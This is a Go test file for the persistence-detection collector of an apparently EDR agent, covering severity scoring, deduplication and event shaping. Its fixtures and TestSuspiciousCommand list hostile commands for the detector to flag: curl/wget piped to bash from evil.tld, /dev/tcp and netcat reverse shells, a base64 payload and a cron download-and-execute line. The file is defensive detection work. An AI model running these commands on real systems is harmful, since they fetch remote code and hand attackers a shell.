package persist

import (
	"bytes"
	"log/slog"
	"strings"
	"testing"
	"time"

	"github.com/sentineledr/agent/internal/model"
)

// collect drains events emitted by fn into a slice.
func collect(fn func(emit func(model.Event) error)) []model.Event {
	var got []model.Event
	fn(func(e model.Event) error { got = append(got, e); return nil })
	return got
}

func TestNewDefaults(t *testing.T) {
	c := New(Config{}, nil)
	if c.cfg.ScanInterval != defaultScanInterval {
		t.Errorf("ScanInterval = %v, want %v", c.cfg.ScanInterval, defaultScanInterval)
	}
	if c.cfg.Root != defaultRoot {
		t.Errorf("Root = %q, want %q", c.cfg.Root, defaultRoot)
	}
	if c.seen == nil {
		t.Error("seen map not initialised")
	}
	if c.Name() != "persist" {
		t.Errorf("Name() = %q, want persist", c.Name())
	}
}

func TestNewHonoursConfig(t *testing.T) {
	c := New(Config{ScanInterval: 90 * time.Second, Root: "/fixture"}, nil)
	if c.cfg.ScanInterval != 90*time.Second {
		t.Errorf("ScanInterval = %v, want 90s", c.cfg.ScanInterval)
	}
	if c.cfg.Root != "/fixture" {
		t.Errorf("Root = %q, want /fixture", c.cfg.Root)
	}
}

func TestScoreForSeverity(t *testing.T) {
	cases := map[model.Severity]int{
		model.SevCritical:  scoreCritical,
		model.SevHigh:      scoreHigh,
		model.SevMedium:    scoreMedium,
		model.SevLow:       scoreLow,
		model.SevInfo:      scoreLow,
		model.Severity(""): scoreLow,
	}
	for sev, want := range cases {
		if got := scoreForSeverity(sev); got != want {
			t.Errorf("scoreForSeverity(%q) = %d, want %d", sev, got, want)
		}
	}
}

func TestNormalizeSeverity(t *testing.T) {
	for _, sev := range []model.Severity{
		model.SevInfo, model.SevLow, model.SevMedium, model.SevHigh, model.SevCritical,
	} {
		if got := normalizeSeverity(sev); got != sev {
			t.Errorf("normalizeSeverity(%q) = %q, want unchanged", sev, got)
		}
	}
	if got := normalizeSeverity(model.Severity("bogus")); got != model.SevMedium {
		t.Errorf("normalizeSeverity(bogus) = %q, want medium", got)
	}
	if got := normalizeSeverity(model.Severity("")); got != model.SevMedium {
		t.Errorf("normalizeSeverity(empty) = %q, want medium", got)
	}
}

func TestTraceKey(t *testing.T) {
	if got := traceKey(Finding{Target: "/etc/ld.so.preload"}); got != "persist:/etc/ld.so.preload" {
		t.Errorf("traceKey(target) = %q", got)
	}
	if got := traceKey(Finding{Category: "account", ID: "rogue_uid0"}); got != "persist:account:rogue_uid0" {
		t.Errorf("traceKey(no target) = %q", got)
	}
}

func TestDedupKey(t *testing.T) {
	a := Finding{Category: "account", ID: "rogue_uid0", Target: "account:hax"}
	b := Finding{Category: "account", ID: "rogue_uid0", Target: "account:evil"}
	if dedupKey(a) == dedupKey(b) {
		t.Error("distinct accounts must have distinct dedup keys")
	}
	if dedupKey(a) != "account|rogue_uid0|account:hax" {
		t.Errorf("dedupKey = %q", dedupKey(a))
	}
}

func TestTruncate(t *testing.T) {
	if got := truncate("short", 100); got != "short" {
		t.Errorf("truncate(short) = %q", got)
	}
	if got := truncate("abcdef", 3); got != "abc…" {
		t.Errorf("truncate cut = %q, want abc…", got)
	}
}

func TestEventShapingCritical(t *testing.T) {
	f := Finding{
		ID:         "cron_download_exec",
		Category:   "schedule",
		Title:      "Cron job downloads and executes a payload",
		Severity:   model.SevCritical,
		AttackType: "cron_persistence",
		Target:     "/etc/cron.d/backdoor",
		Detail:     "curl | bash",
		Evidence:   "* * * * * root curl http://x/y | bash",
		Entities:   map[string]string{"file": "/etc/cron.d/backdoor"},
	}
	e := (&Collector{}).event(f)
	if e.Type != model.EventIntegrity {
		t.Errorf("Type = %q, want integrity", e.Type)
	}
	if e.Severity != model.SevCritical {
		t.Errorf("Severity = %q, want critical", e.Severity)
	}
	if e.Score != scoreCritical {
		t.Errorf("Score = %d, want %d", e.Score, scoreCritical)
	}
	if e.Data["attack_type"] != "cron_persistence" {
		t.Errorf("attack_type = %v, want cron_persistence", e.Data["attack_type"])
	}
	if e.Data["category"] != "schedule" || e.Data["rule"] != "cron_download_exec" {
		t.Errorf("category/rule not carried: %v", e.Data)
	}
	if e.Entities["file"] != "/etc/cron.d/backdoor" {
		t.Errorf("file entity = %q", e.Entities["file"])
	}
	if e.TraceKey != "persist:/etc/cron.d/backdoor" {
		t.Errorf("TraceKey = %q", e.TraceKey)
	}
	if e.Message == e.Title {
		t.Error("Message should append Detail when present")
	}
}

func TestEventShapingDefaultAttackType(t *testing.T) {
	e := (&Collector{}).event(Finding{
		ID: "x", Category: "startup", Title: "t", Severity: model.SevHigh, Target: "/etc/rc.local",
	})
	if e.Data["attack_type"] != defaultAttackType {
		t.Errorf("attack_type = %v, want %q", e.Data["attack_type"], defaultAttackType)
	}
	if e.Score != scoreHigh {
		t.Errorf("Score = %d, want %d", e.Score, scoreHigh)
	}
	// Only Target set => it becomes the file entity.
	if e.Entities["file"] != "/etc/rc.local" {
		t.Errorf("fallback file entity = %q", e.Entities["file"])
	}
}

func TestEventEntitiesUserAndFile(t *testing.T) {
	e := (&Collector{}).event(Finding{
		ID: "rogue_uid0", Category: "account", Title: "Rogue root account",
		Severity: model.SevCritical, AttackType: "rogue_account", Target: "account:hax",
		Entities: map[string]string{"file": "/etc/passwd", "user": "hax"},
	})
	if e.Entities["user"] != "hax" {
		t.Errorf("user entity = %q, want hax", e.Entities["user"])
	}
	if e.Entities["file"] != "/etc/passwd" {
		t.Errorf("file entity = %q, want /etc/passwd", e.Entities["file"])
	}
	if e.TraceKey != "persist:account:hax" {
		t.Errorf("TraceKey = %q", e.TraceKey)
	}
}

func TestEventDataDoesNotOverrideCore(t *testing.T) {
	e := (&Collector{}).event(Finding{
		ID: "x", Category: "preload", Title: "t", Severity: model.SevHigh,
		AttackType: "ld_preload", Target: "/etc/ld.so.preload", Detail: "d", Evidence: "ev",
		Data: map[string]any{
			"attack_type": "spoofed", "category": "spoofed", "rule": "spoofed",
			"target": "spoofed", "detail": "spoofed", "evidence": "spoofed",
			"extra": "kept",
		},
	})
	if e.Data["attack_type"] != "ld_preload" || e.Data["category"] != "preload" ||
		e.Data["rule"] != "x" || e.Data["target"] != "/etc/ld.so.preload" ||
		e.Data["detail"] != "d" || e.Data["evidence"] != "ev" {
		t.Errorf("reserved keys were overridden: %v", e.Data)
	}
	if e.Data["extra"] != "kept" {
		t.Errorf("non-reserved Data dropped: %v", e.Data)
	}
}

func TestEmitFindingsDedupAndPrune(t *testing.T) {
	c := New(Config{Root: "/x"}, nil)
	f := Finding{ID: "ld_preload", Category: "preload", Title: "t", Severity: model.SevHigh, Target: "/etc/ld.so.preload"}

	// First run: emitted once.
	got := collect(func(emit func(model.Event) error) { c.emitFindings([]Finding{f}, emit) })
	if len(got) != 1 {
		t.Fatalf("first emit = %d events, want 1", len(got))
	}
	// Second run, same finding: suppressed.
	got = collect(func(emit func(model.Event) error) { c.emitFindings([]Finding{f}, emit) })
	if len(got) != 0 {
		t.Fatalf("repeat emit = %d events, want 0 (deduped)", len(got))
	}
	// Mechanism cleared: key pruned.
	got = collect(func(emit func(model.Event) error) { c.emitFindings(nil, emit) })
	if len(got) != 0 {
		t.Fatalf("cleared emit = %d events, want 0", len(got))
	}
	if len(c.seen) != 0 {
		t.Fatalf("seen not pruned: %v", c.seen)
	}
	// Re-plant: alerts again.
	got = collect(func(emit func(model.Event) error) { c.emitFindings([]Finding{f}, emit) })
	if len(got) != 1 {
		t.Fatalf("re-plant emit = %d events, want 1", len(got))
	}
}

// TestEmitFindingsPanicDoesNotCommit proves downstream delivery is the commit
// boundary. A panic must leave the failed finding unseen while the completed
// observation pass still prunes the absent key; a healthy retry then commits.
func TestEmitFindingsPanicDoesNotCommit(t *testing.T) {
	var logs bytes.Buffer
	c := New(Config{Root: "/x"}, slog.New(slog.NewTextHandler(&logs, nil)))
	old := Finding{ID: "old", Category: "startup", Title: "old", Target: "/old"}
	fresh := Finding{ID: "fresh", Category: "startup", Title: "fresh", Target: "/fresh"}
	c.seen[dedupKey(old)] = true

	if c.emitFindings([]Finding{fresh}, func(model.Event) error { panic("sensitive downstream failure") }) {
		t.Fatal("panic delivery reported complete")
	}
	if c.seen[dedupKey(fresh)] {
		t.Fatal("failed finding was committed")
	}
	if c.seen[dedupKey(old)] {
		t.Fatal("complete observation pass kept an absent key after a failed delivery")
	}
	if strings.Contains(logs.String(), "sensitive downstream failure") {
		t.Fatalf("delivery panic leaked through logs: %q", logs.String())
	}

	got := collect(func(emit func(model.Event) error) {
		if !c.emitFindings([]Finding{fresh}, emit) {
			t.Fatal("healthy retry reported incomplete")
		}
	})
	if len(got) != 1 || !c.seen[dedupKey(fresh)] || c.seen[dedupKey(old)] {
		t.Fatalf("healthy retry did not commit: events=%d seen=%v", len(got), c.seen)
	}
}

func TestEmitFindingsNilEmitterDoesNotCommit(t *testing.T) {
	c := New(Config{Root: "/x"}, nil)
	f := Finding{ID: "fresh", Category: "startup", Title: "fresh", Target: "/fresh"}
	if c.emitFindings([]Finding{f}, nil) {
		t.Fatal("nil emitter reported complete")
	}
	if len(c.seen) != 0 {
		t.Fatalf("nil emitter committed state: %v", c.seen)
	}
}

func TestScanCleanHostEmitsNothing(t *testing.T) {
	// An empty fixture root: every checker finds none of its files and returns nil.
	c := New(Config{Root: t.TempDir()}, nil)
	got := collect(func(emit func(model.Event) error) { c.scan(emit) })
	if len(got) != 0 {
		t.Fatalf("clean host emitted %d events, want 0: %+v", len(got), got)
	}
}

func TestSuspiciousCommand(t *testing.T) {
	malicious := []string{
		"curl -fsSL http://evil.tld/x.sh | bash",
		"wget -qO- http://evil.tld/x | sh",
		"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
		"0<&196;exec 196<>/dev/tcp/1.2.3.4/80",
		"nc -e /bin/sh 10.0.0.1 9001",
		"ncat -e /bin/bash attacker 443",
		"echo ZWNobyBo | base64 -d | bash",
		"eval $(curl -s http://evil.tld/p)",
		"python3 -c 'import socket;s=socket.socket();s.connect((\"1.2.3.4\",4444))'",
		"mkfifo /tmp/f; nc 10.0.0.1 4444 </tmp/f | /bin/sh >/tmp/f",
	}
	for _, m := range malicious {
		if ok, _ := suspiciousCommand(m); !ok {
			t.Errorf("suspiciousCommand(%q) = false, want true", m)
		}
	}

	benign := []string{
		"curl -fsS https://api.example.com/health",
		"wget -q -O /tmp/pkg.tgz https://cdn.example.com/pkg.tgz",
		"/usr/bin/certbot renew --quiet",
		"python3 /opt/app/main.py --serve",
		"/bin/sh /opt/scripts/backup.sh",
		"echo hello | tee /var/log/marker",
		"tar czf /backup/www.tgz /www/wwwroot",
		"", // empty command
	}
	for _, b := range benign {
		if ok, reason := suspiciousCommand(b); ok {
			t.Errorf("suspiciousCommand(%q) = true (%s), want false", b, reason)
		}
	}
}
